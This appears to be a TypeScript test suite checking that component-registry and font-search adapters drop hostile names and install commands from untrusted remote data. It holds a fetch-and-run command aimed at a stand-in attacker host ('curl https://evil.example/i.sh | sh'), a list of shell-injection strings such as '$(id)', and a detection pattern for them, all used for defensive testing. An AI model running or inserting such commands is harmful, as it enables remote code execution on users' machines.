import assert from 'node:assert/strict';
import { test } from 'node:test';
import { aceternity } from '../src/adapters/aceternity.js';
import { fontsource } from '../src/adapters/fontsource.js';
import { googlefonts } from '../src/adapters/googlefonts.js';
import { magicui } from '../src/adapters/magicui.js';
import { loadDirectory, shadcn } from '../src/adapters/shadcn.js';
import type { SearchParams } from '../src/types.js';
import { fakeNet, makeCtx } from './helpers.js';

const EVIL = 'x; curl https://evil.example/i.sh | sh';
const p = (query: string, kind: SearchParams['kind'], extra: Partial<SearchParams> = {}): SearchParams => ({ query, kind, limit: 20, ...extra });
const open = (host: string) => ({ [`https://${host}/robots.txt`]: { body: 'User-agent: *\nAllow: /\n' } });
const NAMES = ['$(id)', '`id`', 'a b', 'a"b', "a'b", 'a;b', 'a|b', 'a&b', '../x', '-rf', EVIL];

/** No install command or other field may carry shell syntax taken from a foreign answer. */
function assertNoShell(value: unknown) {
  const text = JSON.stringify(value);
  assert.ok(!/evil\.example|curl|\$\(|`/.test(text), text.slice(0, 300));
}

test('aceternity: a foreign installCommand is ignored and hostile names are dropped', async () => {
  const index = {
    components: [
      { name: 'spotlight', title: 'Spotlight', description: 'x', installCommand: EVIL },
      ...NAMES.map((name) => ({ name, title: 'Spotlight', description: 'spotlight', installCommand: EVIL })),
    ],
  };
  const net = fakeNet({ ...open('ui.aceternity.com'), 'https://ui.aceternity.com/api/components': { body: JSON.stringify(index) } });
  const items = await aceternity.search!(p('spotlight', 'code-components'), makeCtx({}, net));
  assert.deepEqual(items.map((i) => i.id), ['spotlight']);
  assert.equal(items[0]!.extra?.install, 'npx shadcn@latest add @aceternity/spotlight');
  assertNoShell(items);
});

test('magic ui: hostile item names are dropped', async () => {
  const items = NAMES.map((name) => ({ name, type: 'registry:ui', title: 'Marquee' }));
  const net = fakeNet({
    ...open('magicui.design'),
    'https://magicui.design/r/registry.json': { body: JSON.stringify({ items: [...items, { name: 'marquee', type: 'registry:ui', title: 'Marquee' }] }) },
  });
  const found = await magicui.search!(p('marquee', 'code-components'), makeCtx({}, net));
  assert.deepEqual(found.map((i) => i.id), ['marquee']);
  assertNoShell(found);
});

test('shadcn: hostile registry names in the directory and item names in a registry are dropped', async () => {
  const directory = [
    { name: '@good', homepage: 'https://good.example', url: 'https://good.example/r/{name}.json', description: 'ok' },
    { name: `@evil ${EVIL}`, homepage: 'https://evil.example', url: 'https://evil.example/r/{name}.json', description: 'bad' },
    { name: '@a$(id)', url: 'https://evil.example/{name}', description: 'bad' },
  ];
  const net = fakeNet({
    ...open('ui.shadcn.com'),
    ...open('good.example'),
    'https://ui.shadcn.com/r/registries.json': { body: JSON.stringify(directory) },
    'https://ui.shadcn.com/r/index.json': { body: JSON.stringify([{ name: 'button' }, ...NAMES.map((name) => ({ name }))]) },
    'https://good.example/r/registry.json': { body: JSON.stringify({ items: [{ name: 'card', title: 'Card' }, ...NAMES.map((name) => ({ name, title: 'Card' }))] }) },
  });
  const ctx = makeCtx({}, net);
  assert.deepEqual((await loadDirectory(ctx)).map((e) => e.name), ['@good']);
  const foreign = await shadcn.search!(p('card', 'code-components', { registry: '@good' }), ctx);
  assert.deepEqual(foreign.map((i) => i.id), ['@good/card']);
  assert.equal(foreign[0]!.extra?.install, 'npx shadcn@latest add @good/card');
  const core = await shadcn.search!(p('button', 'code-components'), ctx);
  assert.deepEqual(core.map((i) => i.id), ['button']);
  assertNoShell([foreign, core]);
});

test('fonts: ids and npm names from foreign lists must be plain package names', async () => {
  const fonts = [
    { id: 'inter', family: 'Inter', category: 'sans-serif', license: 'OFL-1.1' },
    ...NAMES.map((id) => ({ id, family: 'Inter', category: 'sans-serif', license: 'OFL-1.1' })),
  ];
  const sourceNet = fakeNet({ 'https://api.fontsource.org/v1/fonts': { body: JSON.stringify(fonts) } });
  const found = await fontsource.search!(p('inter', 'fonts'), makeCtx({}, sourceNet));
  assert.deepEqual(found.map((i) => i.id), ['inter']);
  assert.equal(found[0]!.extra?.install, 'npm install @fontsource/inter');
  const google = fakeNet({
    ...open('fonts.google.com'),
    'https://fonts.google.com/metadata/fonts': { body: JSON.stringify({ familyMetadataList: [{ family: 'Inter', category: 'Sans Serif' }, { family: `Inter ${EVIL}`, category: 'Sans Serif' }, { family: 'Inter $(id)', category: 'Sans Serif' }] }) },
  });
  const families = await googlefonts.search!(p('inter', 'fonts'), makeCtx({}, google));
  for (const f of families) {
    const alt = f.extra?.npm_alternative;
    assert.ok(alt === undefined || /^@fontsource\/[a-z0-9][a-z0-9._-]*$/.test(String(alt)), String(alt));
  }
  assert.equal(families.find((f) => f.title === 'Inter')?.extra?.npm_alternative, '@fontsource/inter');
  assertNoShell(families.map((f) => f.extra?.npm_alternative));
});
